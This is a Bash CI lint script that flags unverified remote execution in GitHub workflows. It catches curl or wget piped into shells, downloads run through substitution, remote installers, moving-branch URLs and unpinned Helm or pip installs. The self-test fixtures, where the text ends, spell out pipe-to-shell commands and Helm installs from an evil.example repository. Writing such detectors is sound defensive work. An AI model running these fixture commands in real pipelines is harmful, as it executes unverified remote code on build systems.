#!/usr/bin/env bash

##############################################################################
# Workflow supply-chain lint. THIS IS A HEURISTIC LINT, NOT A SECURITY BOUNDARY.
# It catches the common shapes of unverified remote execution so they do not
# creep back in by accident; it does not and cannot prove a workflow safe, and a
# determined author can evade it. Do not rely on it as a control. The real
# protection is review plus the digest-verified helpers it points to.
#
# What it flags in GitHub workflows, composite actions and CI scripts:
#   - a download (curl, wget, "gh api") piped into a shell/interpreter (bash/sh/python/pwsh/...),
#     also through "|&", sudo/env/xargs/timeout/stdbuf/busybox/setsid/doas/nice/nohup wrappers,
#     quoted or parenthesised interpreters, "| source /dev/stdin", "| . /dev/stdin", a
#     "> >(bash)" process-substitution sink, and across physical lines (a line ending in | && ||
#     or a backslash, or the next line STARTING with "|", as in a YAML folded scalar "run: >"),
#   - executing a download via bash <(curl ...), source <(...), ". <(...)" or
#     sh -c "$(curl ...)",
#   - the remote install.python-poetry.org and astral.sh/uv/install* installer scripts,
#   - fetches from moving branches (raw.githubusercontent.com/<owner>/<repo>/main/... and
#     github.com/<owner>/<repo>/(raw|archive)/main/... for main, master, HEAD, develop, dev),
#   - stable.txt / "latest" selectors for downloads,
#   - Helm outside the one verified installer: EVERY use of helm (bare, with a path prefix, quoted,
#     $HELM / ${HELM}, behind command/env/sudo) with the subcommands install, upgrade, pull,
#     fetch, template, repo, dependency/dep, plugin, registry or show, and every use of
#     --dependency-update, --devel, oci:// (and --repo in a command that mentions helm). The ONLY
#     file allowed to call "helm install" is .github/scripts/install-helm-chart.sh (matched by its
#     exact path), which installs a digest-verified local archive. Read-only commands such as
#     "helm version", "helm list" or "helm status" are not flagged.
#   - "pipx install|run|...", pip installs from VCS (git+...) or direct archive URLs, and
#     "pip install -r <file>" without --require-hashes. "pip" may be pip3, python -m pip or uv pip, with
#     global options before "install"; -r, -rFILE, bundled flags (-qr) and every abbreviation of
#     --requirement count as a requirements file; a --require-hashes that directly follows an option
#     that takes a value (--log, -c, --proxy ...) is that option's value and does not count.
#   - a line with ANSI-C quoting (dollar sign + single quote) and a "#" is scanned whole (not modelled).
# Use .github/scripts/download-verified.sh (digest-pinned) or a pinned composite
# action instead (see .github/actions/setup-k3d, setup-kubectl, install-uv, setup-uv-python).
#
# A file that contains a bare carriage return (CR not followed by LF) is rejected with an error:
# the guard cannot tell how a shell or YAML parser would split such a line.
#
# Scope of the default scan (check-workflow-downloads.sh --list prints it): workflows
# (*.yml, *.yaml), EVERY file under .github/actions and .github/scripts (any extension; symlinks
# included, a symlink that does not resolve to a readable regular file fails the run), except this
# guard and the two test scripts that hold the patterns as fixture text (each excluded by its exact
# path, see "fixture_text_scripts" below, which also says why a reviewer must read changes to them).
# The rest of .github/scripts/tests/ IS scanned, because workflows run those scripts.
# Scripts outside .github (scripts/...) are NOT scanned, even when a workflow runs them.
#
# KNOWN NOT DETECTED (non-exhaustive):
#   - download to a file, then run it (curl -o x.sh ...; bash x.sh), also across separate steps,
#   - pip/pipx from direct URLs without an archive suffix, uv tool/uvx, and other index options,
#   - other ecosystems and package managers: npx / npm i -g, go install ...@latest,
#     cargo install, gem, apt/brew repositories, docker images by tag,
#   - obfuscated or indirect forms: variables holding the URL, the interpreter or the helm binary
#     under another name, base64, YAML double-quoted escapes (for example "\x7c" for "|"),
#     commands built inside heredocs, scripts generated at run time, NUL bytes in a file,
#     actions fetching code, scripts under scripts/ that a workflow runs,
#   - a "helm" command whose subcommand is not in the list above (for example "helm search").
#   - pip settings outside the command line (pip.conf, PIP_* variables), pip run through a variable,
#     xargs or "python -c", and pip option abbreviations that this guard does not know.
#
# Exemption: a line that is intentionally exempt can carry a TRAILING shell
# comment "# ci-guard-allow: <non-empty reason>". The marker only counts when
# the "#" starts a comment (outside quotes, preceded by whitespace) and the
# comment starts with the marker; it exempts findings only if EVERY physical
# line of the joined command carries it, so a marker on one continuation line
# can never exempt the other lines. Every exempted finding is printed as an
# "ALLOWED" line so it stays visible in the CI log.
#
# Maintaining the guard:
#   - Run it: "check-workflow-downloads.sh" scans the repository; "--self-test" proves every rule
#     against the fixtures in self_test() below; .github/scripts/tests/test-check-workflow-downloads.sh
#     proves it fails closed. CI runs all three (check-ci-downloads.yml).
#   - Add a rule or a case: add a fixture to self_test() FIRST (expect_flagged <name> <rule> <text>
#     for something that must be flagged, expect_clean <name> <text> for something that must pass,
#     expect_allowed for an exempted one), see it fail with --self-test, then change the awk rules.
#     Add a "good" fixture for every new "bad" one so the rule does not over-match.
#   - "# ci-guard-allow: <reason>" exempts ONE command and prints it in the CI log. It is not a way to
#     silence the guard: use it only for content that is data-only or otherwise unable to run code
#     and say why in the reason. A pull request that adds one needs an explicit justification
#     from its author and the approval of a reviewer who has read that reason. Prefer
#     download-verified.sh, a pinned composite action or a pinned URL over an exemption.
#   - Pins (versions and digests) are bumped as described in .github/ci-tools/pins.env and
#     scripts/python/wait-for-commit-check/requirements.in.
#
# Usage:
#   check-workflow-downloads.sh              scan the default files (see "Scope" above)
#   check-workflow-downloads.sh <file>...    scan the given files
#   check-workflow-downloads.sh --list       print the files the default scan covers
#   check-workflow-downloads.sh --self-test  prove the rules flag bad and pass good patterns
#
# Portability: the awk program sticks to POSIX awk (no gawk extensions, no
# regex intervals, no \x escapes) so it runs on BSD awk (macOS), mawk and gawk.
##############################################################################

set -o nounset
set -o errexit
set -E
set -o pipefail

script_dir="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
github_dir="$(cd -- "${script_dir}/.." && pwd)"
# The default scan skips exactly these files (as paths computed from the guard's own location, never by
# matching a "tests" component anywhere in a path): this script and the two test scripts whose DATA is
# the guard's (and the pip lint's) own fixture text, so they would flag themselves on every fixture line.
# HONEST WARNING: both of these test scripts are EXECUTED by CI (check-ci-downloads.yml), and a whole-file
# exemption means anything added to them later is never scanned. They are exempt on purpose because
# per-line "# ci-guard-allow:" markers are not workable there (dozens of fixture lines, each new fixture
# would need one, and the pip lint ignores the marker anyway). A reviewer MUST read every change to these
# two files as executable code. Everything else in the tests directory IS scanned, including
# test-install-helm-chart.sh, whose few quoted "helm install" strings carry per-line markers instead.
# Do not widen this list to the directory, and add a file only if per-line markers are truly infeasible.
tests_dir="${github_dir}/scripts/tests"
guard_self="${script_dir}/check-workflow-downloads.sh"
fixture_text_scripts=(
  "${tests_dir}/test-check-workflow-downloads.sh"
  "${tests_dir}/test-check-ci-requirements.sh"
)
# The one file that may call "helm install" (compared by its canonical path in scan_file).
helm_exempt_dir="${github_dir}/scripts"
helm_exempt_name="install-helm-chart.sh"

# Prints, for each finding, either
#   "<file>:<line>: [<rule>] <text>"           a violation, or
#   "ALLOWED <file>:<line>: [<rule>] <text>  (reason: <reason>)"   an exempted finding.
# Exit status is the scanner's: 0 when the file was scanned (whether or not there were
# findings), non-zero when it could not be scanned (unreadable or missing file, awk missing
# or failing). Callers MUST check it: this function is typically run in "$(...)", and a
# failure that is not checked would look like "no findings".
scan_file() {
  local bare_cr=0 last_byte helm_ok=0 file_dir exempt_dir
  if [[ ! -f "$1" || ! -r "$1" ]]; then
    echo "check-workflow-downloads: '$1' is not a readable regular file" >&2
    return 1
  fi
  # A bare carriage return (not followed by LF) splits lines differently in awk, in a shell and in
  # a YAML parser, so the result cannot be trusted: refuse the file. CRLF line endings are fine.
  LC_ALL=C grep -q $'\r.' <"$1" || bare_cr=$?
  if [[ "$bare_cr" -gt 1 ]]; then
    echo "check-workflow-downloads: ERROR: could not read '$1'" >&2
    return 1
  fi
  last_byte="$(tail -c 1 <"$1")"
  if [[ "$bare_cr" -eq 0 || "$last_byte" == $'\r' ]]; then
    echo "check-workflow-downloads: ERROR: '$1' contains a bare carriage return (CR not followed by LF); refusing to scan it" >&2
    return 1
  fi
  # The helm rules are off for exactly one file: the verified Helm chart installer.
  file_dir="$(cd -- "$(dirname -- "$1")" && pwd -P)"
  exempt_dir="$(cd -- "$helm_exempt_dir" && pwd -P)"
  if [[ "${file_dir}/${1##*/}" == "${exempt_dir}/${helm_exempt_name}" ]]; then
    helm_ok=1
  fi
  awk -v file="$1" -v helm_ok="$helm_ok" '
    BEGIN {
      sq = "\047"
      ws = "[[:space:]]"
      # Flag (optionally followed by one argument), or VAR=value, after sudo/env/xargs/...
      argre = ws "+-[^[:space:]]+(" ws "+[^-[:space:]|;&()][^[:space:]|;&()]*)?"
      asg = "[A-Za-z_][A-Za-z0-9_]*=[^[:space:]]*"
      dl = "(curl|wget|gh" ws "+api)"
      # A wrapper also takes bare numbers (timeout 10 bash).
      wrapper = "(([^[:space:]|\"" sq "]*/)?(sudo|env|xargs|exec|command|nohup|time|nice|timeout|stdbuf|busybox|setsid|doas)(" argre "|" ws "+" asg "|" ws "+[0-9][0-9.]*[smhd]?)*" ws "+|" asg ws "+)"
      interp = "(bash|sh|ash|zsh|dash|ksh|csh|tcsh|fish|python[0-9.]*|pypy[0-9.]*|perl|ruby|node|deno|bun|php|pwsh|powershell)"
      interp_tail = "([\"" sq ")};&]|" ws "|$)"
      pipe_re = dl ".*(^|[^|])\\|&?" ws "*" wrapper "*[({]?" ws "*[\"" sq "]?([^[:space:]|\"" sq "]*/)?" interp interp_tail
      stdin_re = dl ".*(^|[^|])\\|&?" ws "*" wrapper "*(source|[.])" ws "+(/dev/stdin|/dev/fd/0|/proc/self/fd/0)([[:space:];&|)]|$)"
      sink_re = dl ".*(^|[^<])>[(]" ws "*" wrapper "*[\"" sq "]?([^[:space:]|\"" sq "]*/)?" interp interp_tail
      getter = ws "*((sudo|env)" ws "+)?([^[:space:]]*/)?" dl
      subst_re = "(^|[^A-Za-z0-9_])(eval|bash|sh|zsh|dash|ksh|source|python[0-9.]*|perl|ruby|node|pwsh|powershell)([^A-Za-z0-9_;|][^;|]*)?(\\$[(]|<[(]|`)" getter
      dot_re = "(^|[[:space:];&|(])[.]" ws "+[^;|]*<[(]" getter
      # helm: a helm command word (bare, path prefix, quoted, $HELM, ${HELM}), then an optional run of
      # arguments inside the same simple command, then one of the subcommands below.
      helm_word = "(^|[^A-Za-z0-9_.$-])(helm|[$][{]?[A-Za-z_]*[Hh][Ee][Ll][Mm][A-Za-z0-9_]*[}]?)[\"" sq "]?"
      helm_sub_re = helm_word ws "+([^|;&]*" ws ")?[\"" sq "]?(install|upgrade|pull|fetch|template|repo|dependency|dep|plugin|registry|show)[\"" sq "]?(" ws "|[|;&]|$)"
      helm_any_re = helm_word "(" ws "|$)"
      helm_flag_re = "(^|" ws "|[=\"" sq "])--(devel|dependency-update)([=[:space:]\"" sq "]|$)"
      helm_repo_flag_re = "(^|" ws "|[\"" sq "])--repo([=[:space:]\"" sq "]|$)"
      # "pip", "pip3", "python -m pip", "python -mpip", "uv pip", a quoted path ending in pip: then any
      # global options (--isolated, -q, --cache-dir X ...), then the word "install".
      pip_head = "(^|[^A-Za-z0-9_.-]|-m)pip[0-9.]*[\"" sq "]?" ws "+(" "[^|;&]*" ws ")?install"
      pip_url_re = pip_head ws "[^|;&]*(((git|hg|svn|bzr)[+][a-z]+:)|(https?://[^[:space:]\"" sq "]*[.](whl|zip|tar|tgz|gz|bz2|xz)([[:space:]\"" sq "?#]|$))|(" ws "@" ws "*(https?|file)://))"
      # Options of pip (and "uv pip") that take a value: see pip_scan() below.
      pip_value_opts = " --log --proxy --retries --timeout --exists-action --trusted-host --cert --client-cert --cache-dir --use-feature --use-deprecated --python --keyring-provider --requirement --constraint --editable --target --platform --python-version --implementation --abi --root --prefix --src --upgrade-strategy --install-option --global-option --no-binary --only-binary --progress-bar --index-url --extra-index-url --find-links --root-user-action --report --config-settings --config-setting --group --build-constraint --uploaded-prior-to --index --default-index --index-strategy --resolution --prerelease --python-platform --override --link-mode --reinstall-package --upgrade-package --refresh-package --no-binary-package --only-binary-package --exclude-newer --directory --project --color --config-file --allow-insecure-host --extra "
      pipx_re = "(^|[^A-Za-z0-9_.-])pipx" ws "+([^|;&]*" ws ")?(install|run|inject|reinstall|upgrade)([[:space:]]|$)"
      latest_re = "https?://[^[:space:]\"" sq "]*/latest([/?\"" sq "]|" ws "|$)"
    }
    # Split a physical line into code and a trailing shell comment. A "#" starts a
    # comment only outside quotes and when preceded by whitespace (or at line start),
    # so "#" inside URLs and quoted strings is never treated as a comment.
    #
    # ANSI-C quoting (a dollar sign followed by a single quote) is NOT modelled: inside it a backslash
    # escapes the quote, so a "#" after such a quote cannot be told from one before it. Fail closed
    # instead: a line that has both that opener and a "#" (and is not a pure comment line) is scanned as
    # a whole, so nothing after the "#" can be dropped. Such a line cannot carry a ci-guard-allow marker
    # (it would be flagged), which is intended.
    function split_comment(line,    i, n, c, in_s, in_d, prev) {
      in_s = 0; in_d = 0; prev = " "; n = length(line)
      code = line; cmt = ""
      if (line !~ /^[[:space:]]*#/ && index(line, "$" sq) && index(line, "#")) return
      for (i = 1; i <= n; i++) {
        c = substr(line, i, 1)
        if (c == "\\" && !in_s) { i++; prev = "x"; continue }
        if (c == sq && !in_d) in_s = !in_s
        else if (c == "\"" && !in_s) in_d = !in_d
        else if (c == "#" && !in_s && !in_d && prev ~ /[[:space:]]/) {
          code = substr(line, 1, i - 1); cmt = substr(line, i)
          return
        }
        prev = c
      }
    }
    # pip_scan(seg): seg starts at the pip word of ONE pip command. Sets pip_req (1 when a requirements
    # file is installed: -r FILE, -rFILE, bundled short flags such as -qr, --requirement[=FILE] or ANY
    # abbreviation of it that pip accepts), pip_hashes (1 only for a standalone --require-hashes token)
    # and pip_binary (1 only for a standalone --only-binary=:all: / --only-binary :all:). A flag that
    # directly follows an option that consumes a value is the VALUE of that option (pip install -r r.txt
    # --log --require-hashes logs to a file named "--require-hashes"; hashing stays off), so it does not count.
    # Fail closed: an abbreviation of any value option swallows the next word, even if pip would reject
    # it as ambiguous. NOT handled: pip configuration files and PIP_* environment variables.
    # KEEP IN SYNC with pip_scan() in .github/scripts/check-ci-requirements.sh.
    function pip_takes_value(name,    n, w, k) {
      if (index(" --pre --upgrade --reinstall --refresh ", " " name " ")) return 0
      if (length(name) < 3) return 0
      n = split(pip_value_opts, w, " ")
      for (k = 1; k <= n; k++) if (index(w[k], name) == 1) return 1
      return 0
    }
    function pip_scan(seg,    n, t, i, j, tok, name, ch, eq, seen, consumed) {
      pip_req = 0; pip_hashes = 0; pip_binary = 0
      seen = 0; consumed = 0
      n = split(seg, t, /[[:space:]]+/)
      for (i = 1; i <= n; i++) {
        tok = t[i]
        if (tok == "") continue
        if (!seen) { if (tok == "install") seen = 1; continue }
        if (consumed) {
          if (consumed == 2 && tok == ":all:") pip_binary = 1
          consumed = 0
          continue
        }
        if (tok == "--require-hashes") { pip_hashes = 1; continue }
        if (tok == "--only-binary=:all:") { pip_binary = 1; continue }
        if (tok == "--only-binary") { consumed = 2; continue }
        if (substr(tok, 1, 2) == "--") {
          eq = index(tok, "=")
          name = (eq ? substr(tok, 1, eq - 1) : tok)
          if (length(name) >= 3 && index("--requirement", name) == 1) {
            pip_req = 1
            if (!eq) consumed = 1
          } else if (!eq && pip_takes_value(name)) consumed = 1
        } else if (substr(tok, 1, 1) == "-") {
          for (j = 2; j <= length(tok); j++) {
            ch = substr(tok, j, 1)
            if (ch !~ /[A-Za-z]/) break
            if (ch ~ /[rcetifCp]/) {
              if (ch == "r") pip_req = 1
              if (j == length(tok)) consumed = 1
              break
            }
          }
        }
      }
    }
    function check(text, lineno,    t, rest, seg) {
      t = text
      # Rule: pipe a download into a shell or interpreter.
      if (t ~ pipe_re || t ~ stdin_re || t ~ sink_re)
        report("pipe-to-interpreter", lineno, t)
      # Rule: execute the output of a download via process/command substitution.
      if (t ~ subst_re || t ~ dot_re)
        report("exec-of-download-substitution", lineno, t)
      # Rule: the remote Poetry and uv installer scripts.
      if (t ~ /install\.python-poetry\.org/ || t ~ /astral\.sh\/uv\/([^[:space:]\/]+\/)?install/)
        report("remote-installer", lineno, t)
      # Rule: moving branches as a download source.
      if (t ~ /raw\.githubusercontent\.com\/[^\/[:space:]]+\/[^\/[:space:]]+\/(refs\/heads\/)?(main|master|HEAD|develop|dev)\// || \
          t ~ /github\.com\/[^\/[:space:]]+\/[^\/[:space:]]+\/(raw|archive)\/(refs\/heads\/)?(main|master|HEAD|develop|dev)([\/.]|$)/)
        report("moving-branch-download", lineno, t)
      # Rule: stable.txt / latest selectors.
      if (t ~ /stable(-[0-9.]+)?\.txt/ || t ~ /\/releases\/latest/ || t ~ /\/latest\/download/ || \
          (t ~ /(curl|wget)/ && t ~ latest_re))
        report("mutable-latest-selector", lineno, t)
      # Rule: Helm only through the verified installer script (the exemption is by exact path).
      if (!helm_ok) {
        if (t ~ helm_sub_re || t ~ helm_flag_re || t ~ /oci:\/\// || (t ~ helm_repo_flag_re && t ~ helm_any_re))
          report("helm-outside-verified-installer", lineno, t)
      }
      # Rule: pipx and pip installs from VCS/URLs or from a requirements file without hashes.
      if (t ~ pipx_re)
        report("unverified-pipx-install", lineno, t)
      if (t ~ pip_url_re)
        report("unverified-pip-install", lineno, t)
      rest = t
      while (match(rest, pip_head)) {
        seg = substr(rest, RSTART)
        rest = substr(rest, RSTART + RLENGTH)
        sub(/[|;&].*$/, "", seg)
        pip_scan(seg)
        if (pip_req && !pip_hashes) {
          report("pip-requirements-without-hashes", lineno, t)
          break
        }
      }
    }
    function report(rule, lineno, text) {
      gsub(/^[[:space:]]+/, "", text)
      gsub(/[[:space:]]+$/, "", text)
      if (allowed_all)
        printf "ALLOWED %s:%d: [%s] %s  (reason: %s)\n", file, lineno, rule, text, reasons
      else
        printf "%s:%d: [%s] %s\n", file, lineno, rule, text
    }
    # A finished command is parked ("pending") until the next non-blank line shows whether it
    # continues: a line that STARTS with "|" belongs to the previous command (YAML folded scalars).
    function flush_pending() {
      if (pend_set) {
        allowed_all = pend_allowed
        reasons = pend_reasons
        check(pend_buf, pend_start)
        pend_set = 0
      }
    }
    {
      split_comment($0)
      trimmed = code
      sub(/[[:space:]]+$/, "", trimmed)
      # Blank and comment-only lines neither start nor end a joined command.
      if (trimmed ~ /^[[:space:]]*$/) next
      if (buf == "") {
        if (pend_set && trimmed ~ /^[[:space:]]*[|]/) {
          buf = pend_buf; start = pend_start; allowed_all = pend_allowed; reasons = pend_reasons
          pend_set = 0
        } else {
          flush_pending()
          start = NR; allowed_all = 1; reasons = ""
        }
      }
      if (cmt ~ /^#[[:space:]]*ci-guard-allow:[[:space:]]*[^[:space:]]/) {
        r = cmt
        sub(/^#[[:space:]]*ci-guard-allow:[[:space:]]*/, "", r)
        reasons = (reasons == "" ? r : reasons "; " r)
      } else {
        allowed_all = 0
      }
      # Join continued commands: a line ending in a backslash, |, && or || continues on the
      # next one, so "curl ... |" followed by "bash" is seen as one pipeline. A YAML block
      # scalar header ("run: |") is not a continuation.
      yaml_header = (trimmed ~ /:[[:space:]]*[|>][-+0-9]*$/ || trimmed ~ /^[[:space:]]*-[[:space:]]+[|>][-+0-9]*$/)
      cont = 0
      if (trimmed ~ /\\$/) { sub(/\\$/, "", trimmed); cont = 1 }
      else if (!yaml_header && trimmed ~ /(\|\||&&|\|)$/) cont = 1
      buf = buf trimmed " "
      if (cont) next
      pend_set = 1; pend_buf = buf; pend_start = start; pend_allowed = allowed_all; pend_reasons = reasons
      buf = ""
    }
    END {
      if (buf != "") { pend_set = 1; pend_buf = buf; pend_start = start; pend_allowed = allowed_all; pend_reasons = reasons }
      flush_pending()
    }
  ' <"$1"
}

# Prints violations and exempted ("ALLOWED") findings. Returns 0 when nothing was found, 1 when
# there is any violation and 2 when any file could not be scanned (fail closed: a file that
# was not scanned must never count as clean; 2 takes precedence over 1). Do not call this in
# an "if" or after "||"/"&&" without capturing the status: that disables errexit in here.
scan_files() {
  local found=0 failed=0 out f status
  for f in "$@"; do
    if ! out="$(scan_file "$f")"; then
      printf 'check-workflow-downloads: ERROR: could not scan %s\n' "$f" >&2
      failed=1
      continue
    fi
    if [[ -n "$out" ]]; then
      printf '%s\n' "$out"
      status=0
      grep -qv '^ALLOWED ' <<<"$out" || status=$?
      case "$status" in
        0) found=1 ;;
        1) ;; # only ALLOWED lines
        *)
          printf 'check-workflow-downloads: ERROR: could not evaluate the findings of %s\n' "$f" >&2
          failed=1
          ;;
      esac
    fi
  done
  if ((failed)); then
    return 2
  fi
  return "$found"
}

# Prints the files scanned by default, one per line. Fails (non-zero) if a search directory cannot
# be read. Symlinks are listed too (scan_file refuses one that does not resolve to a readable regular
# file). Excluded: exactly this guard and the fixture_text_scripts (by path), nothing else.
default_targets() {
  local all f x skip
  all="$(
    find "${github_dir}/workflows" \( -type f -o -type l \) \( -name '*.yml' -o -name '*.yaml' \) || exit 1
    find "${github_dir}/actions" "${github_dir}/scripts" \( -type f -o -type l \) || exit 1
  )" || return 1
  while IFS= read -r f; do
    skip=0
    [[ -n "$f" && "$f" != "$guard_self" ]] || skip=1
    for x in "${fixture_text_scripts[@]}"; do
      [[ "$f" != "$x" ]] || skip=1
    done
    if ((skip)); then
      continue
    fi
    printf '%s\n' "$f"
  done <<<"$all"
}

# The fixtures below are literal text on purpose: nothing in them may expand.
# shellcheck disable=SC2016
self_test() {
  local failures=0 cases=0 scan_out dir sq="'"
  # Global on purpose: the EXIT trap runs after this function has returned.
  self_test_dir="$(mktemp -d "${TMPDIR:-/tmp}/check-workflow-downloads.XXXXXX")"
  trap 'rm -rf -- "$self_test_dir"' EXIT
  dir="$self_test_dir"

  # scan_fixture <name>: scans the fixture into $scan_out. A scanner failure fails the case
  # (returns 1) instead of looking like "no findings".
  scan_fixture() {
    if ! scan_out="$(scan_file "${dir}/$1")"; then
      echo "  FAIL scanner error on $1"
      return 1
    fi
  }

  # expect_flagged <name> <rule> <content>: a violation of <rule> must be reported.
  expect_flagged() {
    cases=$((cases + 1))
    printf '%s\n' "$3" >"${dir}/$1"
    if ! scan_fixture "$1"; then
      failures=$((failures + 1))
    elif grep -q "\[$2\]" <<<"$(grep -v '^ALLOWED ' <<<"$scan_out" || true)"; then
      echo "  ok   flagged  [$2] $1"
    else
      echo "  FAIL not flagged [$2] $1"
      failures=$((failures + 1))
    fi
  }
  # expect_clean <name> <content>: no violation and nothing exempted.
  expect_clean() {
    cases=$((cases + 1))
    printf '%s\n' "$2" >"${dir}/$1"
    if ! scan_fixture "$1"; then
      failures=$((failures + 1))
    elif [[ -z "$scan_out" ]]; then
      echo "  ok   clean    $1"
    else
      echo "  FAIL wrongly flagged $1: ${scan_out}"
      failures=$((failures + 1))
    fi
  }
  # expect_allowed <name> <rule> <content>: no violation, and the exemption is printed.
  expect_allowed() {
    cases=$((cases + 1))
    printf '%s\n' "$3" >"${dir}/$1"
    if ! scan_fixture "$1"; then
      failures=$((failures + 1))
    elif ! grep -q '^ALLOWED ' <<<"$scan_out" || grep -qv '^ALLOWED ' <<<"$scan_out"; then
      echo "  FAIL not (only) allowed [$2] $1: ${scan_out}"
      failures=$((failures + 1))
    elif grep -q "^ALLOWED .*\[$2\]" <<<"$scan_out"; then
      echo "  ok   allowed  [$2] $1"
    else
      echo "  FAIL not (only) allowed [$2] $1: ${scan_out}"
      failures=$((failures + 1))
    fi
  }

  echo "Bad patterns (must be flagged):"
  expect_flagged poetry-installer pipe-to-interpreter \
    '        curl -sSL https://install.python-poetry.org | python3 -'
  expect_flagged poetry-installer-rule remote-installer \
    '        curl -sSL https://install.python-poetry.org -o install.py'
  expect_flagged uv-installer pipe-to-interpreter \
    '        curl -LsSf https://astral.sh/uv/install.sh | sh'
  expect_flagged uv-installer-rule remote-installer \
    '        curl -LsSf https://astral.sh/uv/0.13.13/install.sh -o install.sh'
  expect_flagged k3d-installer pipe-to-interpreter \
    '        curl -s https://raw.githubusercontent.com/k3d-io/k3d/main/install.sh | TAG=${K3D_VERSION} bash'
  expect_flagged k3d-installer-branch moving-branch-download \
    '        curl -s https://raw.githubusercontent.com/k3d-io/k3d/main/install.sh | TAG=${K3D_VERSION} bash'
  expect_flagged wget-sudo-sh pipe-to-interpreter \
    '        wget -qO- https://example.com/i.sh | sudo sh'
  expect_flagged curl-env-bash pipe-to-interpreter \
    '        curl -fsSL https://example.com/i.sh | env FOO=1 /bin/bash -s -- --yes'
  expect_flagged process-substitution exec-of-download-substitution \
    '        bash <(curl -s https://example.com/i.sh)'
  expect_flagged command-substitution exec-of-download-substitution \
    '        sh -c "$(curl -fsSL https://example.com/i.sh)"'
  expect_flagged kubectl-stable mutable-latest-selector \
    '        curl -LO "https://storage.googleapis.com/kubernetes-release/release/$(curl -s https://storage.googleapis.com/kubernetes-release/release/stable.txt)/bin/linux/amd64/kubectl"'
  expect_flagged dl-k8s-stable mutable-latest-selector \
    '        VERSION=$(curl -L -s https://dl.k8s.io/release/stable-1.31.txt)'
  expect_flagged releases-latest-download mutable-latest-selector \
    '        curl -L https://github.com/org/tool/releases/latest/download/tool -o tool'
  expect_flagged url-latest mutable-latest-selector \
    '        curl -L https://example.com/tool/latest -o tool'
  expect_flagged url-latest-quoted mutable-latest-selector \
    "        curl -L 'https://example.com/tool/latest' -o tool"
  expect_flagged raw-main-branch moving-branch-download \
    '        curl -sSL https://raw.githubusercontent.com/org/repo/main/script.sh -o script.sh'
  expect_flagged raw-refs-heads-main moving-branch-download \
    '        kubectl apply -f https://raw.githubusercontent.com/org/repo/refs/heads/main/crd.yaml'

  echo "Bad patterns: Helm outside the verified installer script (must be flagged):"
  H=helm-outside-verified-installer
  expect_flagged helm-repo-add $H \
    '        helm repo add redis-stack https://redis-stack.github.io/helm-redis-stack/'
  expect_flagged helm-repo-add-force $H \
    '        helm repo add --force-update redis-stack https://redis-stack.github.io/helm-redis-stack/'
  expect_flagged helm-repo-update $H '        helm repo update'
  expect_flagged helm-install-repo-chart $H \
    '        helm install --wait redis-stack redis-stack/redis-stack --set auth.enabled=false -n redis'
  expect_flagged helm-install-repo-chart-version $H \
    '        helm install redis-stack redis-stack/redis-stack --version 0.4.21 -n redis'
  expect_flagged helm-upgrade-install-repo-chart $H \
    '        helm upgrade --install redis-stack redis-stack/redis-stack -n redis'
  expect_flagged helm-install-oci $H \
    '        helm install x oci://ghcr.io/org/charts/x --version 1.2.3'
  expect_flagged helm-install-url $H \
    '        helm install x https://example.com/charts/x-1.2.3.tgz'
  expect_flagged helm-install-variable $H \
    '        helm install x "$CHART" -n redis'
  expect_flagged helm-install-local-directory $H \
    '        helm install x ./chart -f ./values.yaml'
  expect_flagged helm-install-local-archive-is-not-exempt $H \
    '        helm install --wait redis-stack ./redis-stack-0.4.21.tgz --set auth.enabled=false -n redis'
  expect_flagged helm-install-values-tgz-lookalike $H \
    '        helm install x repo/x --set chart=x.tgz'
  expect_flagged helm-install-values-file-tgz $H \
    '        helm install x repo/x -f overrides.tgz'
  expect_flagged helm-install-flag-argument-tgz $H \
    '        helm install x repo/x --description a.tgz'
  expect_flagged helm-install-tgz-name-with-repo-flag $H \
    '        helm install x x.tgz --repo https://evil.example/charts'
  expect_flagged helm-install-repo-flag-equals $H \
    '        helm install --repo=https://evil.example/ x x.tgz'
  expect_flagged helm-install-tgz-variable-suffix $H \
    '        helm install x "${CHART}.tgz"'
  expect_flagged helm-install-tgz-dot-suffix $H \
    '        helm install x chart.tgz.evil'
  expect_flagged helm-pull-then-install-local $H \
    '        helm pull redis-stack/redis-stack --version 0.4.21 && helm install x ./x.tgz'
  expect_flagged helm-install-dependency-update $H \
    '        helm install x ./x.tgz --dependency-update'
  expect_flagged helm-lint-dependency-update-flag-only $H \
    '        helm lint ./chart --dependency-update'
  expect_flagged helm-lint-devel-flag-only $H \
    '        helm lint ./chart --devel'
  expect_flagged helm-list-repo-flag-only $H \
    '        helm list -A --repo=https://evil.example/charts'
  expect_flagged helm-install-devel $H \
    '        helm install x ./x.tgz --devel'
  expect_flagged helm-template-pipe-kubectl $H \
    '        helm template x repo/x | kubectl apply -f -'
  expect_flagged helm-pull $H '        helm pull oci://ghcr.io/org/charts/x --version 1.2.3'
  expect_flagged helm-fetch $H '        helm fetch repo/x'
  expect_flagged helm-show-values $H '        helm show values ./x-1.2.3.tgz'
  expect_flagged helm-dependency-update $H '        helm dependency update ./chart'
  expect_flagged helm-dep-build $H '        helm dep build ./chart'
  expect_flagged helm-plugin-install $H '        helm plugin install https://example.com/plugin'
  expect_flagged helm-registry-login $H '        helm registry login ghcr.io -u me --password-stdin'
  expect_flagged oci-reference-anywhere $H '        echo "chart=oci://ghcr.io/org/charts/x"'
  expect_flagged helm-absolute-path $H '        /usr/local/bin/helm install x repo/x'
  expect_flagged helm-relative-path $H '        ./bin/helm install x repo/x'
  expect_flagged helm-quoted $H '        "helm" install x repo/x'
  expect_flagged helm-single-quoted $H "        'helm' install x repo/x"
  expect_flagged helm-variable $H '        $HELM install x repo/x'
  expect_flagged helm-variable-braced $H '        ${HELM} install x repo/x'
  expect_flagged helm-variable-quoted $H '        "$HELM" install x repo/x'
  expect_flagged helm-variable-lowercase $H '        "${helm_bin}" upgrade --install x repo/x'
  expect_flagged helm-command-prefix $H '        command helm install x repo/x'
  expect_flagged helm-env-prefix $H '        env KUBECONFIG=/tmp/kc helm install x repo/x'
  expect_flagged helm-sudo-prefix $H '        sudo helm install x repo/x'
  expect_flagged helm-bash-c $H "        bash -c 'helm install x repo/x'"
  expect_flagged helm-global-flag-then-install $H \
    '        helm --kube-context k3d-test install x repo/x'
  expect_flagged helm-install-after-and $H \
    '        kubectl create namespace redis && helm install x repo/x -n redis'
  expect_flagged helm-install-multiline $H \
    $'        helm install --wait x \\\n          repo/x -n redis'
  expect_flagged helm-repo-flag-on-multiline $H \
    $'        helm list \\\n          --repo https://evil.example/charts'
  expect_flagged helm-install-with-local-tgz-in-other-command $H \
    '        helm install x repo/x -n redis; tar -czf out.tgz data'
  expect_flagged helm-subcommand-after-pipe-in-same-line $H \
    '        echo y | helm install x repo/x'

